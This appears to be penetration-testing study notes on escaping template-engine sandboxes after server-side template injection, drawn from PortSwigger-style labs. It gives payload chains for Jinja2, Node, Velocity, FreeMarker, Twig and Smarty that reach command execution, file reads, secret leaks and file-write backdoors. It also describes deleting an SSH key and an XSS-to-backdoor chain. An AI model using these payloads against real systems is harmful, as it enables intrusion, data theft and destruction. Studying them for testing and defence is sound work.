# Sandbox escape and object chains

Distilled from notes 01, 04, 05, 15, 19, 20. Paraphrased. The core idea (note 15): a sandbox is a fence around the objects a template must touch; its security is defined by the REACHABILITY of what it allows, not what it forbids. If any allowed object, or a chain of properties/methods from it, reaches the runtime, the fence breaks.

## The mental model
- Unsandboxed: `SSTI -> template execution -> dangerous function -> RCE`.
- Sandboxed: direct dangerous funcs blocked. Escape path: `explore accessible objects -> find an unexpected capability -> chain objects/methods -> reach the runtime (or a developer object) -> impact`.
- Even when RCE is blocked, developer-supplied objects open file read, source disclosure, secret leak, and destructive actions.

## Explore the environment
1. Find the self/namespace object: Twig `_self`, Smarty `self`, Jinja2 `self`, Velocity bruteforce, Node `root`/`this`.
2. Enumerate variables:
   - Twig: `{{_context|keys|join(',')}}` lists all developer vars (note 05).
   - Jinja2: `{{ self.__dict__ }}`, `{{ config }}`, globals via `__globals__`.
   - Java: `${T(java.lang.System).getenv()}` (note 04).
   - Node: `{{this.__proto__}}` / `for(var prop in x)` (Pug, note 01).
   - Else bruteforce var names (Burp Intruder wordlist / SecLists burp-parameter-names).
3. Shortlist developer-supplied objects (undocumented, especially likely to hold secrets or dangerous methods); study each per template.

## Object chains to the runtime

**Jinja2 (Python)** - walk the class hierarchy to any class, then to OS execution:
```
''.__class__.__mro__[1].__subclasses__()        # object -> every subclass
# find subprocess.Popen / os._wrap_close / warnings.catch_warnings, then call it
```
Shortcut through globals of any reachable function: `cycler.__init__.__globals__`, `lipsum.__globals__`, `get_flashed_messages.__globals__`, `request.application.__globals__` -> `.os.popen('id').read()`.

**Node.js (Handlebars/Pug/EJS/Nunjucks)** - prototype + module traversal:
```
this.__proto__.constructor                       # reach Function / Object
process.mainModule.constructor._load('child_process').exec('id')   # when require/global.require is undefined (note 20)
root.process.mainModule.require('child_process') # Pug (note 01)
```

**Velocity (Java)** - `$class` ClassTool reflection (note 01):
```
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
```

**Hardened Java engines (FreeMarker `DefaultMemberAccessPolicy`, verified in the PortSwigger sandboxed-FreeMarker EXPERT lab)** - the policy blacklists the *execution* primitives (`Class.newInstance`, `Constructor.newInstance`, `Method.invoke` - they render null/missing) while leaving the *lookups* open (`getProtectionDomain`, `.classLoader`, `loadClass`, `getMethod`, `getConstructor`). So the Kettle-era `?new()`/`Execute`/`newInstance` chains fail. The escape is to stop trying to instantiate and instead chain DIRECT getters on an in-scope live object to a static capability - e.g. a file read via `product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve(path).toURL().openStream().readAllBytes()`. First MAP the sandbox (probe each primitive: renders = allowed, null/missing = blacklisted member, "not allowed" = resolver block), then route around the blocked step with a getter chain. See `engine-payloads.md` (FreeMarker).

**Twig sandbox (PHP)** - `checkMethodAllowed` returns true for `Twig_TemplateInterface` objects, so `_self.displayBlock` becomes a universal method-call gadget (note 01):
```
{{_self.displayBlock("id",[],{"id":[userObject,"vulnerableMethod"]})}}
```
Or route a system function through a callback-accepting filter (`|filter`, `|map`, `|sort`) - note 05's `{%block X%}whoamiINTIGRITIsystem{%endblock%}{%set y=block('X')|split('INTIGRITI')%}{{[y|first]|map(y|last)|join}}`.

**Smarty secure mode (PHP)** - static-method calls survive the function whitelist: `self::getStreamVariable()` (file read), `Smarty_Internal_Write_File::writeFile(...)` (file write backdoor), `self::clearConfig()` (returns a Smarty-typed object for the type hint) (note 01).

## Developer-supplied object chains (no RCE needed)
When the engine is locked down but the app exposes its own objects (note 15, PortSwigger custom-exploit lab):
1. Error messages leak the object + source path (e.g. avatar error disclosing `user.setAvatar()` and `/home/carlos/User.php`).
2. Use an exposed method to read files: `user.setAvatar('/home/carlos/User.php','image/jpg')` then read the avatar -> source disclosure.
3. Source reveals a dangerous method (`user.gdprDelete()`); chain it for a destructive action (delete `/home/carlos/.ssh/id_rsa`).
Secrets/file read via developer objects (note 05): `{{secrets.MYSQL_PASSWD}}`, `{{files.get_style_sheet('../../../../../etc/passwd')}}`.

## Stored-XSS-to-SSTI chain (privilege bridge)
When you cannot edit templates directly but an admin can (note 01, Alfresco): use a stored XSS to make the privileged user install your template backdoor (CSRF to the template-write endpoint), e.g. a FreeMarker `Execute?new()` backdoor. Also XWiki's `$doc.save` saves as the VIEWER's rights -> a low-priv page backdoors itself when an admin views it.
